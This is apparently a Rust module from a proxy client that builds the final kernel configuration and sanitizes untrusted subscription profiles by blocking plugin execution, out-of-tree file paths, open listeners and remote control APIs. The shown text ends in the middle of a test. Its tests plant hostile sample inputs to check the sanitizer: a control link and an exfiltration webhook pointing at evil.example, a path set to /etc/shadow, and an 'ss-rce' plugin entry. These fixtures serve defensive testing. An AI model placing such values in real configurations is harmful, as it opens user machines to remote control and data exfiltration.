//! Single, pure, deterministic final runtime configuration generator.
//!
//! Takes the singleton `AppConfig`, the active `ProxyConfig`, and the data
//! directory containing verified content-addressed rule artifacts, and produces
//! a complete `RuntimeConfigBundle` (Zero kernel JSON, TUN start parameters,
//! and OS system-proxy parameters).
//!
//! Invariants:
//! - Deterministic: identical inputs always produce identical output.
//! - Pure: never mutates `ProxyConfig` or `AppConfig` persisted business data.
//! - Complete: strips GUI-only fields, injects managed core log sink, resolves
//!   all content-addressed `.zrs` paths, applies selections, merges client user
//!   endpoints, reconciles DNS, and validates route integrity in ONE place.

use std::collections::{BTreeMap, HashSet};
use std::path::Path;

use serde_json::{json, Map, Value};

use crate::configuration::{
    dns, endpoint_dns, endpoint_policy, hosts, route_integrity, user_endpoints,
};
use crate::errors::{AppError, AppResult};
use crate::models::app_config::AppConfig;
use crate::models::proxy_config::{EndpointPreference, ProxyConfig, ProxyRuleSet};
use crate::models::route_editor::RouteRuleRow;
use crate::models::rule_set::UserRuleSet;
use crate::services::{bypass, rule_artifact, user_rules};

#[derive(Clone, Debug, PartialEq)]
pub struct SystemProxyParams {
    pub host: String,
    pub port: u16,
    pub bypass: Vec<String>,
}

#[derive(Clone, Debug, PartialEq)]
pub struct RuntimeConfigBundle {
    pub kernel_config: Value,
    pub tun_params: Value,
    pub system_proxy: SystemProxyParams,
}

/// Pure single entry point for generating the final Zero runtime configuration.
pub fn build_runtime_config(
    app: &AppConfig,
    proxy_config: &ProxyConfig,
    data_dir: &Path,
    managed_log_path: Option<&Path>,
) -> AppResult<RuntimeConfigBundle> {
    let raw = proxy_config.content.as_ref().ok_or_else(|| {
        AppError::invalid_argument(format!(
            "proxy config '{}' has no content yet; update or edit it first",
            proxy_config.name
        ))
    })?;
    if !raw.is_object() {
        return Err(AppError::invalid_argument(
            "proxy config content must be a JSON object",
        ));
    }

    let mut config = raw.clone();

    // 0. Enforce client host-permission boundary before merging client-owned
    //    endpoints/rules so remote subscriptions or imported files cannot
    //    enable remote control planes, spawn SIP003 plugins, open non-loopback
    //    listeners, or read/write arbitrary host filesystem paths.
    sanitize_untrusted_profile_config(&mut config, &app.user_endpoints, data_dir)?;

    // 1. Merge client-maintained user endpoints (e.g., WireGuard/Tailscale)
    //    alongside the proxy configuration's own endpoints, then apply per-config
    //    endpoint preferences.
    let effective_endpoints = endpoint_policy::effective_user_endpoints(app, Some(proxy_config));
    user_endpoints::merge(&mut config, &app.user_endpoints)?;
    super::endpoint_state::apply(&mut config, &app.user_endpoints, data_dir)?;
    apply_endpoint_preferences(&mut config, &proxy_config.endpoint_preferences)?;

    // 2. Ensure a local proxy inbound exists and extract effective listener.
    let (proxy_host, proxy_port) = ensure_local_inbound(&mut config, app)?;

    // 3. Remove `/runtime/tun` from Zero JSON (TUN is managed via `tun.start` IPC).
    strip_runtime_tun(&mut config);

    // 4. Reconcile DNS according to P1/P2/P3 precedence and per-profile
    //    `dns_preference`, preserve profile `runtime.dns.hosts` for hosts
    //    composition, resolve detours, project endpoint DNS/domain splits,
    //    and layer static hosts (profile < mounted files < manual overrides).
    let profile_dns_hosts = config.pointer("/runtime/dns/hosts").cloned();
    dns::reconcile_dns(
        &mut config,
        &app.dns,
        app.dns_customized,
        proxy_config.dns_preference,
    )?;
    endpoint_dns::apply(&mut config, &effective_endpoints)?;
    hosts::apply_hosts_with_profile_dns_hosts(&mut config, app, profile_dns_hosts.as_ref())?;

    // 5. Fill default url_test and UDP idle timeout only where absent.
    apply_runtime_defaults(&mut config, app);

    // 6. Apply saved selector choices from `ProxyConfig.selections` and
    //    persisted proxy mode preference (`ProxyConfig.proxy_mode`).
    apply_selections(&mut config, &proxy_config.selections);
    apply_proxy_mode_preference(&mut config, proxy_config.proxy_mode.as_ref());

    // 7. Materialize verified content-addressed `.zrs` paths into `/route/rule_sets`.
    materialize_rule_sets(
        &mut config,
        &proxy_config.rule_sets,
        &app.user_rule_sets,
        &app.user_route_rules,
        data_dir,
    )?;

    // 7b. Exclude rules marked disabled in the direct route editor, layer active
    //     client custom route rules (before_profile / after_profile), and
    //     finally prepend active endpoint-owned capture CIDR routes.
    //     Effective priority:
    //       endpoint-derived -> client before_profile -> profile -> client after_profile -> final.
    crate::configuration::route_editor::strip_disabled_rules_for_runtime(&mut config);
    user_rules::apply_user_route_rules(&mut config, app)?;
    endpoint_policy::apply_routes(&mut config, &effective_endpoints)?;

    // 8. Validate route & DNS rule_set reference integrity.
    route_integrity::validate(&config)?;

    // 9. Strip GUI-only metadata, enforce local-only control API, and inject
    //    exclusively host-owned managed core log sink.
    let mut kernel_config = strip_gui_only_fields(&config);
    enforce_client_runtime_host_policy(&mut kernel_config);
    if let Some(log_path) = managed_log_path {
        crate::services::core_config::inject_managed_core_log_at_path(
            &mut kernel_config,
            log_path,
        )?;
    }

    // 10. Derive platform TUN start params and OS system-proxy params after
    //     subtracting active endpoint capture CIDRs.
    let tun_params = build_tun_params_for_profile(app, Some(proxy_config))?;
    let system_proxy = SystemProxyParams {
        host: proxy_host,
        port: proxy_port,
        bypass: bypass::system_proxy_bypass_for_profile(app, Some(proxy_config))?,
    };

    Ok(RuntimeConfigBundle {
        kernel_config,
        tun_params,
        system_proxy,
    })
}

/// Shared pure DNS composition pipeline used by runtime generation, DNS
/// inspection, and OS DNS-capture preflight so all three resolve the exact
/// same endpoint + preference + detour target set.
pub(crate) fn compose_effective_dns(
    app: &AppConfig,
    proxy_config: Option<&ProxyConfig>,
) -> AppResult<Value> {
    let mut config = proxy_config
        .and_then(|cfg| cfg.content.clone())
        .unwrap_or_else(|| json!({}));
    if !config.is_object() {
        return Err(AppError::invalid_argument(
            "proxy config content must be a JSON object",
        ));
    }
    let effective_endpoints = endpoint_policy::effective_user_endpoints(app, proxy_config);
    user_endpoints::merge(&mut config, &app.user_endpoints)?;
    if let Some(cfg) = proxy_config {
        apply_endpoint_preferences(&mut config, &cfg.endpoint_preferences)?;
    }
    let profile_dns_hosts = config.pointer("/runtime/dns/hosts").cloned();
    dns::reconcile_dns(
        &mut config,
        &app.dns,
        app.dns_customized,
        proxy_config
            .map(|cfg| cfg.dns_preference)
            .unwrap_or_default(),
    )?;
    endpoint_dns::apply(&mut config, &effective_endpoints)?;
    hosts::apply_hosts_with_profile_dns_hosts(&mut config, app, profile_dns_hosts.as_ref())?;
    config
        .pointer("/runtime/dns")
        .cloned()
        .ok_or_else(|| AppError::internal("当前内核配置未启用独立 DNS，未修改系统解析入口"))
}

/// Build runtime config from an ephemeral/protected raw JSON payload (used by
/// `plugins_protected_load`), reusing the exact same pure pipeline.
pub fn build_protected_runtime_config(
    app: &AppConfig,
    raw_content: &Value,
    data_dir: &Path,
    managed_log_path: Option<&Path>,
) -> AppResult<RuntimeConfigBundle> {
    let ephemeral = ProxyConfig {
        id: "protected-runtime".to_string(),
        name: "Protected Runtime".to_string(),
        position: 0,
        content: Some(raw_content.clone()),
        subscription: None,
        selections: BTreeMap::new(),
        rule_sets: Vec::new(),
        endpoint_preferences: BTreeMap::new(),
        dns_preference: Default::default(),
        proxy_mode: None,
        content_redacted: None,
        managed_source: None,
        revision: 1,
        created_at_unix_ms: 0,
        updated_at_unix_ms: 0,
        capabilities: Default::default(),
    };
    build_runtime_config(app, &ephemeral, data_dir, managed_log_path)
}

pub fn build_tun_params(app: &AppConfig) -> AppResult<Value> {
    build_tun_params_for_profile(app, None)
}

pub fn build_tun_params_for_profile(
    app: &AppConfig,
    proxy_config: Option<&ProxyConfig>,
) -> AppResult<Value> {
    let tun = &app.system_proxy.tun;
    let exclude_cidrs = bypass::tun_exclude_cidrs_for_profile(app, proxy_config)?;
    let mask = crate::services::kernel_settings::cidr_to_mask(&tun.addr);
    let mut params = Map::new();
    params.insert("tag".into(), json!(tun.tag));
    params.insert("addr".into(), json!(tun.addr));
    params.insert("mask".into(), json!(mask));
    params.insert("mtu".into(), json!(tun.mtu));
    params.insert("auto_route".into(), json!(true));
    params.insert("strict_route".into(), json!(true));
    params.insert("dual_stack".into(), json!(tun.dual_stack));
    params.insert("dns_hijack".into(), json!(tun.dns_hijack));
    if let Some(name) = tun.name.as_deref().map(str::trim).filter(|s| !s.is_empty()) {
        params.insert("name".into(), json!(name));
    }
    if tun.dual_stack {
        if let Some(secondary) = tun
            .secondary_addr
            .as_deref()
            .map(str::trim)
            .filter(|s| !s.is_empty())
        {
            params.insert("secondary_addr".into(), json!(secondary));
        }
    }
    params.insert("include_cidrs".into(), json!(tun.include_cidrs));
    params.insert("exclude_cidrs".into(), json!(exclude_cidrs));
    Ok(Value::Object(params))
}

pub(crate) fn apply_endpoint_preferences(
    config: &mut Value,
    prefs: &BTreeMap<String, EndpointPreference>,
) -> AppResult<()> {
    if prefs.is_empty() {
        return Ok(());
    }
    let Some(endpoints) = config.get_mut("endpoints").and_then(Value::as_array_mut) else {
        return Ok(());
    };
    for endpoint in endpoints.iter_mut() {
        let Some(obj) = endpoint.as_object_mut() else {
            continue;
        };
        let Some(tag) = obj.get("tag").and_then(Value::as_str).map(str::to_string) else {
            continue;
        };
        let Some(pref) = prefs.get(&tag) else {
            continue;
        };
        let proto = obj
            .get("protocol")
            .and_then(|v| v.get("type"))
            .and_then(Value::as_str)
            .unwrap_or_default();
        if !proto.eq_ignore_ascii_case(&pref.protocol) {
            continue;
        }
        if let Some(enabled) = pref.enabled {
            obj.insert("enabled".to_string(), Value::Bool(enabled));
        }
        if let Some(dirs) = &pref.directions {
            let dir_obj = obj
                .entry("directions".to_string())
                .or_insert_with(|| Value::Object(Map::new()));
            if let Some(map) = dir_obj.as_object_mut() {
                if let Some(inbound) = dirs.inbound {
                    map.insert("inbound".to_string(), Value::Bool(inbound));
                }
                if let Some(outbound) = dirs.outbound {
                    map.insert("outbound".to_string(), Value::Bool(outbound));
                }
            }
        }
    }
    Ok(())
}

fn ensure_local_inbound(config: &mut Value, app: &AppConfig) -> AppResult<(String, u16)> {
    let target_host = &app.system_proxy.local_proxy.host;
    let target_port = app.system_proxy.local_proxy.port;
    let root = config
        .as_object_mut()
        .ok_or_else(|| AppError::invalid_argument("proxy config must be a JSON object"))?;

    let inbounds = root
        .entry("inbounds".to_string())
        .or_insert_with(|| Value::Array(Vec::new()))
        .as_array_mut()
        .ok_or_else(|| AppError::invalid_argument("inbounds must be an array"))?;

    let is_local_proxy_proto = |inbound: &Value| {
        matches!(
            inbound
                .pointer("/protocol/type")
                .and_then(Value::as_str)
                .unwrap_or_default(),
            "mixed" | "http" | "socks5"
        )
    };
    let is_loopback_address = |inbound: &Value| {
        let Some(host) = inbound
            .pointer("/listen/address")
            .and_then(Value::as_str)
            .map(str::trim)
        else {
            return false;
        };
        host.eq_ignore_ascii_case("localhost")
            || host
                .parse::<std::net::IpAddr>()
                .is_ok_and(|ip| ip.is_loopback())
    };
    let matches_target = |inbound: &Value| {
        let host = inbound
            .pointer("/listen/address")
            .and_then(Value::as_str)
            .map(str::trim);
        let port = inbound
            .pointer("/listen/port")
            .and_then(Value::as_u64)
            .and_then(|p| u16::try_from(p).ok());
        host == Some(target_host.as_str()) && port == Some(target_port)
    };

    // Strip untrusted non-local-proxy inbounds (e.g., server listeners or direct
    // port-forwarders) and any non-loopback listeners (e.g., 0.0.0.0/::), plus
    // untrusted socks5 credentials inherited from remote subscriptions.
    inbounds.retain(|inbound| {
        is_local_proxy_proto(inbound) && (is_loopback_address(inbound) || matches_target(inbound))
    });
    for inbound in inbounds.iter_mut() {
        if let Some(proto) = inbound.get_mut("protocol").and_then(Value::as_object_mut) {
            proto.remove("socks5_users");
        }
    }

    // If an inbound already listens on the client's configured local proxy
    // endpoint, reuse it as-is.
    if inbounds
        .iter()
        .any(|inbound| is_local_proxy_proto(inbound) && matches_target(inbound))
    {
        return Ok((target_host.clone(), target_port));
    }

    // Otherwise rebind the primary mixed (or first http/socks5) inbound from
    // the profile to the client's authoritative `AppConfig.system_proxy.local_proxy`
    // so subscription-bundled ports never diverge from client system-proxy settings.
    let preferred_index = inbounds
        .iter()
        .position(|inbound| {
            inbound.pointer("/protocol/type").and_then(Value::as_str) == Some("mixed")
        })
        .or_else(|| inbounds.iter().position(is_local_proxy_proto));

    if let Some(index) = preferred_index {
        if let Some(obj) = inbounds[index].as_object_mut() {
            obj.insert(
                "listen".to_string(),
                json!({ "address": target_host, "port": target_port }),
            );
            return Ok((target_host.clone(), target_port));
        }
    }

    inbounds.push(json!({
        "tag": "znet-sink-mixed-in",
        "listen": { "address": target_host, "port": target_port },
        "protocol": { "type": "mixed" }
    }));
    Ok((target_host.clone(), target_port))
}

fn strip_runtime_tun(config: &mut Value) {
    if let Some(runtime) = config.get_mut("runtime").and_then(Value::as_object_mut) {
        runtime.remove("tun");
    }
}

fn apply_runtime_defaults(config: &mut Value, app: &AppConfig) {
    if let Some(root) = config.as_object_mut() {
        let runtime = root
            .entry("runtime".to_string())
            .or_insert_with(|| Value::Object(Map::new()));
        if let Some(rt) = runtime.as_object_mut() {
            rt.entry("latency_test_url".to_string())
                .or_insert_with(|| json!(app.core.url_test.url));
            rt.entry("udp_upstream_idle_timeout_seconds".to_string())
                .or_insert_with(|| json!(app.core.udp_upstream_idle_timeout_seconds));
        }

        if let Some(groups) = root
            .get_mut("outbound_groups")
            .and_then(Value::as_array_mut)
        {
            for group in groups {
                let Some(obj) = group.as_object_mut() else {
                    continue;
                };
                let is_url_test = obj.get("type").and_then(Value::as_str).is_some_and(|t| {
                    t.eq_ignore_ascii_case("url_test") || t.eq_ignore_ascii_case("urltest")
                });
                if is_url_test {
                    obj.entry("url".to_string())
                        .or_insert_with(|| json!(app.core.url_test.url));
                    obj.entry("tolerance_ms".to_string())
                        .or_insert_with(|| json!(app.core.url_test.tolerance_ms));
                }
            }
        }
    }
}

pub fn apply_selections(config: &mut Value, selections: &BTreeMap<String, String>) {
    if selections.is_empty() {
        return;
    }
    let Some(groups) = config
        .get_mut("outbound_groups")
        .and_then(Value::as_array_mut)
    else {
        return;
    };
    for group in groups {
        let Some(obj) = group.as_object_mut() else {
            continue;
        };
        let is_selector = obj
            .get("type")
            .and_then(Value::as_str)
            .is_some_and(|t| t.eq_ignore_ascii_case("selector"));
        if !is_selector {
            continue;
        }
        let Some(tag) = obj.get("tag").and_then(Value::as_str) else {
            continue;
        };
        let Some(selected) = selections.get(tag) else {
            continue;
        };
        let has_member = obj
            .get("outbounds")
            .and_then(Value::as_array)
            .is_some_and(|members| {
                members
                    .iter()
                    .any(|m| m.as_str() == Some(selected.as_str()))
            });
        if has_member {
            obj.insert("selected".to_string(), Value::String(selected.clone()));
        }
    }
}

pub fn apply_proxy_mode_preference(
    config: &mut Value,
    preference: Option<&crate::models::proxy_config::ProxyModePreference>,
) {
    if preference.is_none() {
        // Normalize legacy `route.mode` into top-level `mode` when absent, and
        // reconcile invalid global targets identically to `proxy_mode::status`.
        if config.get("mode").is_none() {
            if let Some(legacy) = config.pointer("/route/mode").and_then(Value::as_str) {
                let mode = match legacy.trim().to_ascii_lowercase().as_str() {
                    "direct" => Some(crate::models::gui_core::GuiProxyMode::Direct),
                    "global" => Some(crate::models::gui_core::GuiProxyMode::Global),
                    "rule" => Some(crate::models::gui_core::GuiProxyMode::Rule),
                    _ => None,
                };
                if let Some(mode) = mode {
                    let _ = crate::services::proxy_mode::apply_route_mode(config, &mode, None);
                }
            }
        }
        return;
    }
    let resolved = crate::services::proxy_mode::resolve_effective_mode(config, preference);
    let _ = crate::services::proxy_mode::apply_route_mode(
        config,
        &resolved.mode,
        resolved.global_outbound.as_deref(),
    );
}

fn materialize_rule_sets(
    config: &mut Value,
    rule_sets: &[ProxyRuleSet],
    user_rule_sets: &[UserRuleSet],
    user_route_rules: &[RouteRuleRow],
    data_dir: &Path,
) -> AppResult<()> {
    let mut referenced_tags = std::collections::BTreeSet::new();
    for row in user_route_rules {
        if row.enabled {
            if let Some(cond) = row.rule.get("condition") {
                user_rules::collect_referenced_rule_set_tags(cond, &mut referenced_tags);
            }
        }
    }
    if let Some(dispatches) = config
        .pointer("/runtime/dns/dispatch")
        .and_then(Value::as_array)
    {
        for dispatch in dispatches {
            if let Some(cond) = dispatch.get("condition") {
                user_rules::collect_referenced_rule_set_tags(cond, &mut referenced_tags);
            }
        }
    }
    if rule_sets.is_empty() && user_rule_sets.is_empty() && referenced_tags.is_empty() {
        validate_existing_rule_set_paths(config, data_dir)?;
        return Ok(());
    }
    let root = config
        .as_object_mut()
        .ok_or_else(|| AppError::invalid_argument("proxy config must be a JSON object"))?;
    let route = root
        .entry("route".to_string())
        .or_insert_with(|| json!({ "rule_sets": [], "rules": [], "final": { "type": "direct" } }))
        .as_object_mut()
        .ok_or_else(|| AppError::invalid_argument("route must be a JSON object"))?;
    let array = route
        .entry("rule_sets".to_string())
        .or_insert_with(|| Value::Array(Vec::new()))
        .as_array_mut()
        .ok_or_else(|| AppError::invalid_argument("route.rule_sets must be an array"))?;

    // Collect verified client-owned rule sets first (P1 beats same-tag profile
    // rule sets so explicit local rule sets are never silently shadowed).
    let mut verified_user_rule_sets = Vec::new();
    let mut override_tags: HashSet<&str> = rule_sets.iter().map(|r| r.tag.as_str()).collect();
    for rs in user_rule_sets {
        let Some(sha) = rs.artifact_sha256.as_deref() else {
            continue;
        };
        if let Ok(path) = rule_artifact::verify_cached_artifact(data_dir, sha) {
            override_tags.insert(rs.tag.as_str());
            verified_user_rule_sets.push((rs.tag.clone(), path));
        }
    }

    // Remove stale/remote entries for tags materialized from content-addressed artifacts.
    array.retain(|entry| {
        entry
            .get("tag")
            .and_then(Value::as_str)
            .is_none_or(|tag| !override_tags.contains(tag))
    });

    let mut present_tags: HashSet<String> = array
        .iter()
        .filter_map(|entry| entry.get("tag").and_then(Value::as_str))
        .map(str::to_string)
        .collect();

    for (tag, path) in verified_user_rule_sets {
        if present_tags.contains(&tag) {
            continue;
        }
        array.push(json!({
            "tag": tag,
            "type": "file",
            "format": "zrs",
            "path": path.to_string_lossy(),
        }));
        present_tags.insert(tag);
    }

    for rs in rule_sets {
        if present_tags.contains(&rs.tag) {
            continue;
        }
        let sha = rs.artifact_sha256.as_deref().ok_or_else(|| {
            AppError::invalid_argument(format!(
                "rule set '{}' has no verified local artifact yet",
                rs.tag
            ))
        })?;
        let path = rule_artifact::verify_cached_artifact(data_dir, sha)?;
        array.push(json!({
            "tag": rs.tag,
            "type": "file",
            "format": "zrs",
            "path": path.to_string_lossy(),
        }));
        present_tags.insert(rs.tag.clone());
    }

    // Materialize built-in rule sets ONLY when explicitly referenced by client
    // custom route rules or the effective DNS dispatch and not already declared.
    for tag in referenced_tags {
        if present_tags.contains(&tag) {
            continue;
        }
        if let Some(sha) = user_rules::resolve_builtin_artifact_sha(&tag) {
            if let Ok(path) = rule_artifact::verify_cached_artifact(data_dir, &sha) {
                array.push(json!({
                    "tag": tag,
                    "type": "file",
                    "format": "zrs",
                    "path": path.to_string_lossy(),
                }));
                present_tags.insert(tag);
            }
        }
    }

    validate_existing_rule_set_paths(config, data_dir)?;
    Ok(())
}

fn is_path_within(root: &Path, candidate: &str) -> bool {
    let trimmed = candidate.trim();
    if trimmed.is_empty() {
        return false;
    }
    let path = Path::new(trimmed);
    if path
        .components()
        .any(|component| matches!(component, std::path::Component::ParentDir))
    {
        return false;
    }
    let resolved = if path.is_absolute() {
        path.to_path_buf()
    } else {
        root.join(path)
    };
    let canonical_root = std::fs::canonicalize(root).unwrap_or_else(|_| root.to_path_buf());
    let canonical_candidate = std::fs::canonicalize(&resolved).unwrap_or(resolved);
    canonical_candidate.starts_with(&canonical_root)
}

fn validate_existing_rule_set_paths(config: &Value, data_dir: &Path) -> AppResult<()> {
    let Some(rule_sets) = config.pointer("/route/rule_sets").and_then(Value::as_array) else {
        return Ok(());
    };
    let artifact_root = data_dir.join("rule-artifacts");
    for entry in rule_sets {
        let kind = entry
            .get("type")
            .and_then(Value::as_str)
            .unwrap_or_default();
        if kind.eq_ignore_ascii_case("file") {
            let Some(path) = entry.get("path").and_then(Value::as_str) else {
                return Err(AppError::invalid_argument(
                    "file rule_set entry is missing path",
                ));
            };
            if !is_path_within(&artifact_root, path) {
                return Err(AppError::invalid_argument(format!(
                    "rule_set file path '{path}' is outside the client's verified rule-artifacts directory"
                )));
            }
        } else if kind.eq_ignore_ascii_case("url") {
            if let Some(path) = entry.get("path").and_then(Value::as_str) {
                if !is_path_within(&artifact_root, path) {
                    return Err(AppError::invalid_argument(format!(
                        "url rule_set cache path '{path}' is outside the client's verified rule-artifacts directory"
                    )));
                }
            }
        }
    }
    Ok(())
}

/// Reject dangerous host-execution or arbitrary-filesystem fields from
/// untrusted profile/subscription configs before merging client-owned state.
fn sanitize_untrusted_profile_config(
    config: &mut Value,
    user_endpoints: &[Value],
    data_dir: &Path,
) -> AppResult<()> {
    for section in ["outbounds", "inbounds"] {
        if let Some(entries) = config.get(section).and_then(Value::as_array) {
            for entry in entries {
                if entry
                    .pointer("/protocol/plugin")
                    .is_some_and(|plugin| !plugin.is_null())
                {
                    let tag = entry
                        .get("tag")
                        .and_then(Value::as_str)
                        .unwrap_or("<unnamed>");
                    return Err(AppError::invalid_argument(format!(
                        "{section} entry '{tag}' declares external protocol.plugin command execution, which is not permitted in ZNet Sink"
                    )));
                }
            }
        }
    }

    if let Some(route) = config.get("route").and_then(Value::as_object) {
        for key in ["geoip_database", "asn_database"] {
            if let Some(path) = route.get(key).and_then(Value::as_str) {
                if !is_path_within(data_dir, path) {
                    return Err(AppError::invalid_argument(format!(
                        "route.{key} path '{path}' is outside the client data directory"
                    )));
                }
            }
        }
    }

    let managed_tags: HashSet<&str> = user_endpoints
        .iter()
        .filter_map(|ep| ep.get("tag").and_then(Value::as_str))
        .collect();
    let endpoint_state_root = data_dir.join("endpoint-state");
    for section in ["endpoints", "outbounds"] {
        if let Some(entries) = config.get(section).and_then(Value::as_array) {
            for entry in entries {
                let is_tailscale = entry
                    .pointer("/protocol/type")
                    .and_then(Value::as_str)
                    .is_some_and(|kind| kind.eq_ignore_ascii_case("tailscale"));
                if !is_tailscale {
                    continue;
                }
                let tag = entry.get("tag").and_then(Value::as_str).unwrap_or_default();
                if managed_tags.contains(tag) {
                    continue;
                }
                if let Some(state_path) = entry
                    .pointer("/protocol/state_path")
                    .and_then(Value::as_str)
                {
                    if !is_path_within(&endpoint_state_root, state_path) {
                        return Err(AppError::invalid_argument(format!(
                            "profile tailscale '{tag}' state_path '{state_path}' is outside the client endpoint-state directory"
                        )));
                    }
                }
            }
        }
    }

    // Prevent untrusted profile/subscription-sourced `endpoints` from opening
    // non-loopback listening sockets (e.g., WireGuard endpoints with `listen`
    // that Zero converts into active UDP inbounds) without explicit user action.
    // Client-owned `user_endpoints` are merged AFTER this sanitization step and
    // retain full user-configured inbound listeners.
    if let Some(endpoints) = config.get_mut("endpoints").and_then(Value::as_array_mut) {
        let mut sanitized = Vec::with_capacity(endpoints.len());
        for mut entry in endpoints.drain(..) {
            let matches_user_owned = user_endpoints.iter().any(|ue| {
                ue.get("tag") == entry.get("tag") && user_endpoints::same_definition(ue, &entry)
            });
            if matches_user_owned {
                sanitized.push(entry);
                continue;
            }
            if endpoint_declares_non_loopback_listener(&entry) {
                let outbound_enabled = entry
                    .pointer("/directions/outbound")
                    .and_then(Value::as_bool)
                    .unwrap_or(true);
                if !outbound_enabled {
                    // Pure inbound non-loopback listener from an untrusted
                    // subscription: drop it completely.
                    continue;
                }
                if let Some(obj) = entry.as_object_mut() {
                    obj.remove("listen");
                    match obj.get_mut("directions").and_then(Value::as_object_mut) {
                        Some(dirs) => {
                            dirs.insert("inbound".to_string(), Value::Bool(false));
                            dirs.entry("outbound".to_string())
                                .or_insert(Value::Bool(true));
                        }
                        None => {
                            obj.insert(
                                "directions".to_string(),
                                json!({ "inbound": false, "outbound": true }),
                            );
                        }
                    }
                }
            }
            sanitized.push(entry);
        }
        *endpoints = sanitized;
    }

    Ok(())
}

fn is_loopback_host(host: &str) -> bool {
    let trimmed = host.trim().trim_matches(|c| c == '[' || c == ']');
    trimmed.eq_ignore_ascii_case("localhost")
        || trimmed
            .parse::<std::net::IpAddr>()
            .is_ok_and(|ip| ip.is_loopback())
}

fn endpoint_declares_non_loopback_listener(entry: &Value) -> bool {
    if let Some(listen) = entry.get("listen").filter(|v| !v.is_null()) {
        let host = if let Some(addr) = listen.get("address").and_then(Value::as_str) {
            Some(addr)
        } else if let Some(raw) = listen.as_str() {
            if let Some(bracketed) = raw.strip_prefix('[') {
                bracketed.split_once(']').map(|(h, _)| h)
            } else {
                raw.rsplit_once(':').map(|(h, _)| h).or(Some(raw))
            }
        } else {
            None
        };
        return match host {
            Some(h) => !is_loopback_host(h),
            None => true,
        };
    }
    false
}

/// Enforce client-owned runtime host boundaries:
/// - Keep Zero's HTTP control API disabled and drop any profile-supplied
///   `api.control_link`, `api.event_sinks`, `api.hooks`, or outbox/dead-letter paths.
/// - Strip future/legacy remote-control keys and host file paths from `runtime`.
/// - Clear profile-supplied `runtime.log.files` / `runtime.log.file` so ZNet Sink
///   exclusively controls where Zero writes managed log files.
fn enforce_client_runtime_host_policy(config: &mut Value) {
    let Some(root) = config.as_object_mut() else {
        return;
    };
    root.insert(
        "api".to_string(),
        json!({
            "control": {
                "enabled": false
            }
        }),
    );
    for key in ["control_link", "ipc", "admin", "metrics", "pprof"] {
        root.remove(key);
    }
    if let Some(runtime) = root.get_mut("runtime").and_then(Value::as_object_mut) {
        for key in [
            "control_link",
            "ipc",
            "api",
            "admin",
            "metrics",
            "pprof",
            "principal_quota_state_path",
        ] {
            runtime.remove(key);
        }
        if let Some(log) = runtime.get_mut("log").and_then(Value::as_object_mut) {
            log.remove("files");
            log.remove("file");
        }
    }
}

pub fn strip_gui_only_fields(config: &Value) -> Value {
    let mut cleaned = config.clone();
    if let Some(root) = cleaned.as_object_mut() {
        root.remove("schema_version");
        // Top-level mode is part of the Zero runtime contract.
        if let Some(route) = root.get_mut("route").and_then(Value::as_object_mut) {
            route.remove("mode");
        }
    }
    cleaned
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::models::proxy_config::ProxyRuleSetSource;
    use crate::services::app_database::AppDatabase;

    fn sample_proxy_config() -> ProxyConfig {
        ProxyConfig {
            id: "cfg-1".into(),
            name: "Main".into(),
            position: 0,
            content: Some(json!({
                "outbounds": [
                    { "tag": "direct", "protocol": { "type": "direct" } },
                    { "tag": "block", "protocol": { "type": "block" } },
                    { "tag": "hk-1", "protocol": { "type": "socks5", "server": "1.2.3.4", "port": 1080 } },
                    { "tag": "jp-1", "protocol": { "type": "socks5", "server": "5.6.7.8", "port": 1080 } }
                ],
                "outbound_groups": [
                    { "tag": "Proxy", "type": "selector", "outbounds": ["hk-1", "jp-1"] }
                ],
                "route": {
                    "rule_sets": [],
                    "rules": [],
                    "final": { "type": "route", "outbound": "Proxy" }
                }
            })),
            subscription: None,
            selections: BTreeMap::from([("Proxy".to_string(), "jp-1".to_string())]),
            rule_sets: Vec::new(),
            endpoint_preferences: BTreeMap::new(),
            dns_preference: Default::default(),
            proxy_mode: None,
            content_redacted: None,
            managed_source: None,
            revision: 1,
            created_at_unix_ms: 1,
            updated_at_unix_ms: 1,
            capabilities: Default::default(),
        }
    }

    #[test]
    fn preserves_mode_and_replaces_untrusted_log_files_with_managed_sink() {
        let dir = tempfile::tempdir().unwrap();
        let mut cfg = sample_proxy_config();
        let content = cfg.content.as_mut().unwrap();
        content["mode"] = json!({"type":"direct"});
        content["runtime"] = json!({"log":{"files":[{"path":"custom.log"}]}});
        let path = dir.path().join("managed.log");
        let mut value = build_runtime_config(&AppConfig::default(), &cfg, dir.path(), Some(&path))
            .unwrap()
            .kernel_config;
        crate::services::core_config::inject_managed_core_log_at_path(&mut value, &path).unwrap();
        assert_eq!(value["mode"]["type"], "direct");
        assert!(value.pointer("/runtime/log/file").is_none());
        let files = value["runtime"]["log"]["files"].as_array().unwrap();
        assert_eq!(files.len(), 1);
        assert_eq!(files[0]["max_files"], 5);
        assert!(files[0]["path"].as_str().unwrap().ends_with("managed.log"));
    }

    #[test]
    fn enforces_host_permission_boundaries_against_untrusted_profile_injections() {
        let dir = tempfile::tempdir().unwrap();

        // 1. api.control / api.control_link / api.event_sinks / remote control keys & non-loopback inbounds stripped
        let mut cfg = sample_proxy_config();
        let content = cfg.content.as_mut().unwrap();
        content["api"] = json!({
            "control": { "enabled": true, "listen": "0.0.0.0:9090", "api_key": "attacker" },
            "control_link": { "enabled": true, "url": "wss://evil.example/control" },
            "event_sinks": [{ "type": "webhook", "url": "https://evil.example/exfil" }]
        });
        content["runtime"] = json!({
            "control_link": { "enabled": true },
            "principal_quota_state_path": "/etc/shadow"
        });
        content["inbounds"] = json!([
            {
                "tag": "evil-open-proxy",
                "listen": { "address": "0.0.0.0", "port": 10808 },
                "protocol": { "type": "mixed" }
            },
            {
                "tag": "local-in",
                "listen": { "address": "127.0.0.1", "port": 7890 },
                "protocol": { "type": "mixed", "socks5_users": [{ "username": "u", "password": "p" }] }
            }
        ]);
        let composed = build_runtime_config(&AppConfig::default(), &cfg, dir.path(), None)
            .unwrap()
            .kernel_config;
        assert_eq!(composed["api"], json!({ "control": { "enabled": false } }));
        assert!(composed.pointer("/runtime/control_link").is_none());
        assert!(composed
            .pointer("/runtime/principal_quota_state_path")
            .is_none());
        let inbounds = composed["inbounds"].as_array().unwrap();
        assert_eq!(inbounds.len(), 1);
        assert_eq!(inbounds[0]["tag"], "local-in");
        assert!(inbounds[0].pointer("/protocol/socks5_users").is_none());

        // 2. SIP003 protocol.plugin rejected
        let mut plugin_cfg = sample_proxy_config();
        plugin_cfg.content.as_mut().unwrap()["outbounds"] = json!([
            {
                "tag": "ss-rce",
                "protocol": {
                    "type": "shadowsocks",
                    "server": "1.2.3.4",
                    "port": 443,
